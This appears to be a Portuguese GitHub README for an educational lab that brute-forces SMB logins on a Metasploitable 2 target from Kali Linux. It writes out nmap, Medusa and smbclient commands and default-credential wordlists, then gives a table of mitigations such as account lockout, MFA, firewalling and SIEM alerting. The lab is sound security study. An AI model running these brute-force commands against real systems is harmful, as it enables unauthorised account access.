# 🛡️ Simulação de Ataque de Força Bruta no Protocolo SMB e Medidas de Mitigação

![Status](https://shields.io)
![Área](https://shields.io)
![Ferramentas](https://shields.io)

> **⚠️ Aviso Legal:** Este projeto foi desenvolvido exclusivamente para fins educacionais e de estudo em Segurança da Informação em um ambiente virtual totalmente isolado e controlado. Não utilize estas técnicas em sistemas sem autorização prévia.

---

## 🎯 1. Objetivo do Projeto
Demonstrar, em um ambiente controlado e isolado, como credenciais corporativas vulneráveis podem ser exploradas por meio de ataques de força bruta paralelos no protocolo **SMB (Server Message Block)**, além de apresentar uma análise crítica e medidas defensivas eficazes para mitigar esse tipo de ameaça.

---

## 🖥️ 2. Arquitetura do Ambiente (Laboratório)
Toda a infraestrutura foi configurada em uma rede virtual interna isolada (*Host-Only* ou *Rede NAT*), sem exposição à internet externa:

* **Máquina Atacante:** Kali Linux (`192.168.56.101`)
* **Máquina Alvo:** Metasploitable 2 (`192.168.56.102`)
* **Ferramentas Utilizadas:** `Nmap`, `Medusa` e `smbclient`

---

## ⚙️ 3. Passo a Passo da Execução Técnica

### Etapa 1: Reconhecimento e Varredura (Nmap)
Enumeração de serviços para confirmar se o protocolo SMB está ativo e quais portas estão expostas no alvo:

```bash
nmap -sV -p 139,445 192.168.56.102
```
* **Resultado obtido:** Portas `139/tcp` e `445/tcp` identificadas como abertas, executando o serviço Samba.

### Etapa 2: Preparação das Wordlists
Criação de listas personalizadas contendo nomes de usuários e senhas fracas ou padrão:

```bash
# Criando wordlist de usuários
cat << 'EOF' > wordlists/usuarios.txt
root
admin
user
msfadmin
service
EOF

# Criando wordlist de senhas
cat << 'EOF' > wordlists/senhas.txt
123456
admin
password
msfadmin
toor
12345
EOF
```

### Etapa 3: Ataque de Força Bruta Paralelo (Medusa)
Execução automatizada da ferramenta Medusa para testar múltiplas combinações simultaneamente contra o módulo de autenticação SMB:

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M smbnt -t 4
```
* `-h`: Define o endereço IP do alvo.
* `-U` e `-P`: Indicam os caminhos das wordlists de usuários e senhas.
* `-M smbnt`: Especifica o módulo de ataque para o protocolo SMB.
* `-t 4`: Define o número de conexões paralelas (*threads*).
* **Resultado obtido:** Descoberta da credencial válida (`Usuário: msfadmin` | `Senha: msfadmin`).

### Etapa 4: Validação do Acesso (smbclient)
Com as credenciais obtidas, valida-se o acesso listando e conectando aos diretórios compartilhados na rede:

```bash
# Listar compartilhamentos disponíveis no servidor
smbclient -L //192.168.56.102 -U msfadmin

# Acessar um compartilhamento específico (exemplo: tmp)
smbclient //192.168.56.102/tmp -U msfadmin
```

---

## 🛡️ 4. Análise Crítica e Defesa (Blue Team)

O domínio de ferramentas clássicas permanece indispensável mesmo na era da Inteligência Artificial e da Autenticação Multifator (MFA), pois falhas básicas de configuração continuam sendo a principal porta de entrada em ambientes corporativos.

| Vulnerabilidade Explorada | Medida de Mitigação Recomendada |
| :--- | :--- |
| **Senhas fracas ou padrão** | Implementar políticas rigorosas de complexidade mínima (tamanho, caracteres especiais, rotação) e banir senhas padrão de fábrica. |
| **Tentativas ilimitadas de login** | Configurar bloqueio temporário de conta (*Account Lockout*) após 3 a 5 tentativas falhas consecutivas para inviabilizar ataques automatizados. |
| **Autenticação de fator único** | Habilitar **MFA (Autenticação Multifator)** para exigir um segundo fator de validação além da senha. |
| **Exposição desnecessária do SMB** | Restringir o acesso às portas `139` e `445` via firewall apenas para endereços internos autorizados e desativar protocolos legados (SMBv1). |
| **Falta de monitoramento e alertas** | Integrar logs de autenticação a um **SIEM** com regras calibradas para detectar picos de falhas de login, reduzindo falsos-positivos. |

---

## 📄 5. Documentação Completa
O relatório técnico formatado com todos os detalhes deste laboratório está disponível neste repositório: [Relatório Técnico (PDF)](./relatorio-tecnico.pdf).
